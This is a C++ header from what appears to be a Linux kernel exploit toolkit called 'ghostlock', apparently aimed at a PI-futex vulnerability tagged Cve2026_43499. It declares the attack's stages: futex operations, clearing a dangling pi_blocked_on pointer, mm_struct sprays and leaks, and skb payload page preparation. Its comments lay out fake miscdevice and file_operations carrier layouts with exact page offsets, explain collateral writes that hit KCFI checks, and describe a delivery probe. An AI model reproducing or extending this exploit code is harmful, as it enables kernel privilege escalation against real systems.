#ifndef GHOSTLOCK_SUPPORT_DECLS_HPP
#define GHOSTLOCK_SUPPORT_DECLS_HPP

#include <cstddef>
#include "support/status.hpp"
#include <cstdint>
#include <sys/types.h>

#include "memory/payload_builder.h"

namespace ghostlock::support {
    void read_first_line(const char *path, char *buf, size_t len);

    void log_startup_context(void);

    /* Machine state at a stage boundary -- cores' actual speed, temperature,
     * load and free memory. See the definition for why it is called rarely. */
    void log_environment(const char *tag);

    void log_sync(void);

    [[noreturn]] void fail_stop_dirty_race(const char *reason,
                                           int32_t error_number) noexcept;

    void disable_rseq_for_thread(void);

    void init_p0_profile(void);

    long futex_op(
        uint32_t *uaddr, int32_t op, uint32_t val,
        const void *timeout_or_value, uint32_t *uaddr2, uint32_t val3);

    /* Force the kernel to clear this thread's dangling task->pi_blocked_on.
     * Only the blocking PI-futex path rewrites the field (ETIMEDOUT clears
     * it), and it must run on the thread that owns the pointer. */
    long ghost_disarm(const char *why, int32_t *err_out);

    /* Lab only (GHOSTLOCK_LAB_SKIP_DISARM=1): skip both post-route disarms
     * (the route's own and the worker's) for the carrier insert. The flag is
     * armed around the insert's fork so the earlier W1 route keeps its disarm
     * (its ghost would otherwise poison the mm_struct spray). Never set by
     * the product. */
    void lab_arm_skip_disarm(bool on);

    bool lab_skip_disarm();

    long sched_setattr_tid(int32_t tid, int32_t nice_value);

    void put64(unsigned char *p, size_t off, uint64_t value);

    void put32(unsigned char *p, size_t off, uint32_t value);

    pid_t clone_child(void);

    pid_t clone_leak_child(void);

    int32_t open_memfd(pid_t child);

    void kill_child(pid_t child);

    void close_reclaim_sockets(void);

    int32_t quarantine_reclaim_sockets(void);

    void release_quarantined_reclaim_sockets(void);

    Status stash_prebuilt_page(void);

    Status activate_prebuilt_page(void);

    void discard_prebuilt_page(void);

    void cleanup_page_prepare_state(void);

    int32_t clone_memfd(void);

    void prepare_ctxs(void);

    int32_t prepare_skb_payload(uintptr_t base,
                                std::size_t slab_size,
                                std::size_t send_size,
                                const ghostlock::memory::WriteRequest *request);

    /* leak_only: run the spray and the mm_struct leak, then tear the spray
     * down without preparing a payload page. Used by the profile-generation
     * stride probe; the attack path always calls the default form. */
    uintptr_t prepare_kernel_page(const ghostlock::memory::WriteRequest *request,
                                  bool leak_only = false);

    uintptr_t prepare_good_kernel_page(const ghostlock::memory::WriteRequest &request);

    /* The KDP stage's miscdevice/simple_attr page carrier. `prepare_skb_payload`
     * fills the page from this plan when armed; every address is a runtime VA
     * (text symbols already carry the slide; the list successor is the image
     * VA of uinput_misc.list). The carrier objects live at fixed page offsets
     * (C 0x100, D 0x180, fops 0x40, fmt 0x70), clear of the route's fake
     * lock/waiter/task. */
    struct CarrierPagePlan {
        bool active = false;
        uint32_t minor = 0;
        /* D's minor must differ from C's: two opens of one node both bind C
         * (misc_open returns the first minor match), so fd_d would never reach
         * D and the write/retarget protocol collapses. Validated in QEMU with
         * C=127 (/dev/ashmem) and D=223 (/dev/uinput). */
        uint32_t second_minor = 0;
        uintptr_t set = 0;      /* debugfs_u64_set */
        uintptr_t get = 0;      /* debugfs_u64_get */
        uintptr_t write = 0;    /* simple_attr_write */
        uintptr_t read = 0;     /* simple_attr_read */
        uintptr_t llseek = 0;   /* default_llseek */
        uintptr_t uinput_list = 0; /* &uinput_misc.list, image VA */
        uintptr_t misc_list = 0;   /* &misc_list, image VA (list.prev) */
        uint32_t miscdevice_minor = 0;
        uint32_t miscdevice_fops = 0;
        uint32_t miscdevice_list = 0;
        uint32_t simple_attr_set = 0;
        uint32_t simple_attr_data = 0;
        uint32_t simple_attr_fmt = 0;
        uint32_t simple_attr_mutex = 0;
        uint32_t fops_owner = 0;
        uint32_t fops_llseek = 0;
        uint32_t fops_read = 0;
        uint32_t fops_write = 0;
        /* The delivery probe's sentinel offset inside the payload page and
         * the per-attempt value written there. The stage points a read-only
         * proc_dointvec sysctl entry's `data` at base + probe_off and reads
         * the file: one inline 32-bit load from the page, no pointer taken
         * from it (docs/analysis/kdp-delivery-oracle-plan.md). 0 disables the
         * sentinel fill (a profile without the probe). */
        uint32_t probe_off = 0;
        uint32_t probe_sentinel = 0;
    };

    /* The probe sentinel's page offset: first 4 KiB, past the carrier objects
     * (0x800..0x960) and clear of the route's fake lock/waiter/task. */
    inline constexpr uint32_t kDeliveryProbeOff = 0x980;

    /* Carrier objects' page offsets. They must stay inside the payload's
     * FIRST 4 KiB page: 2026-12-01 device run (disarm skipped) walked a head
     * pointing at page+0x7060 whose bytes were zero — the skb copy covers the
     * first page only, which is why the route's structures below 0x1000 work
     * and a 0x7000 carrier does not. The tcp layout needs 0xe80..0x6888 and
     * does not use this carrier. The format string sits at 0x800, the fake
     * fops table at 0x820, controller C at 0x8a0 and data D at 0x900.
     *
     * C must NOT be at fops+0x40 (it was 0x860 = 0x820+0x40 until 2026-12-04).
     * The insert's parked write erases the page pi node whose parent is the
     * value &C.list = C+0x18; __rb_change_child's collateral then stores at
     * parent+0x8/+0x10 = C+0x20/C+0x28. With C = fops+0x40 that is exactly
     * fops+0x60/+0x68, and +0x68 is `file_operations.open`: the insert's own
     * store clobbers the (unused, zero) open slot with the write target, and
     * the first misc_open of the carrier node calls that data address. On 6.6
     * this is a KCFI fatal exception (measured 2026-12-04); the 0x40 distance
     * is the bug, not the carrier concept. At fops+0x80 the collateral lands
     * in the unused fops slots +0xa0/+0xa8 and `open` stays zero. */
    inline constexpr uint32_t kCarrierPageOff = 0x800;
    inline constexpr uint32_t kCarrierFopsOff = 0x820;
    inline constexpr uint32_t kCarrierCOff = 0x8a0;
    inline constexpr uint32_t kCarrierDOff = 0x900;

    void arm_carrier_page(const CarrierPagePlan &plan);

    void disarm_carrier_page();

    bool carrier_page_armed();

    /* Force a single route write through the prepared payload page even when
     * the profile is page-free (the KDP carrier insertion). While forced,
     * page_free_run() is false, so the write prepares/uses the page and the
     * routes ignore the profile's anchor. The stage arms it around exactly
     * that one write; every other stage stays page-free. */
    void arm_page_route();

    void disarm_page_route();

    bool page_route_forced();

    /* Reuse the page the stage prepared itself (its fake_* carry the resolved
     * insertion value) instead of preparing a fresh one inside attack_write. */
    void arm_prepared_page();

    void disarm_prepared_page();

    bool prepared_page_armed();

    /* Parked walk (the carrier stage's route writes): after the route reports,     * the worker threads park instead of tearing down -- the owner never
     * unlocks the target futex and the waiter thread never returns, so the
     * stamped rt_mutex_waiter on its kernel stack stays valid. The caller runs
     * this inside a forked child that parks forever (see
     * Cve2026_43499Policy::parked_write and the GhostSam reference: on a miss
     * or after delivery the walk process must never exit). While armed,
     * run_main_route_threads skips request_stop()/join(); the consumer is
     * stopped, the owner and waiter park themselves. */
    void arm_parked_walk();

    void disarm_parked_walk();

    bool parked_walk_armed();

    /* wake_on_pulse: the select route publishes the fd it is blocked on (the
     * never-ready timerfd, duplicated into the fd set) and the consumer arms it
     * right after a successful pulse, so the pselect returns within
     * microseconds instead of sleeping the whole window. The reference driver
     * does the same ("window follows pulse"); it is what keeps the window from
     * outliving the walk it was built for. */
    void publish_route_wake_fd(int32_t fd);

    void route_wake_pselect();

    /* Page-free Stage 3: the run's effective mode (route policy ∧ profile W1
     * scratch ∧ profile route lock anchor). `page_free_reason` is the first
     * missing conjunct, for the run's one-line evidence. */
    bool page_free_run(void);

    const char *page_free_reason(void);

    /* Page-free Stage 3: derive the write layout for `request` without a
     * payload page, install it in heap.current and zero every page verdict
     * field, so a route can stamp against the anchors only. Returns 0 when
     * the profile's stated scratch cannot resolve or a value-carrying write
     * has no value source. */
    int32_t prepare_page_free_context(const ghostlock::memory::WriteRequest &request);

    /* Run up to max_rounds unprivileged leak rounds for the slab-stride
     * verifier and print its evidence table ([stride] lines). Returns whether
     * one candidate held every nonzero vote. The caller must have installed the
     * profile and initialized the runtime configuration. */
    bool probe_mm_stride(std::size_t sizeof_mm, std::size_t max_rounds);
} // namespace ghostlock::support

#endif
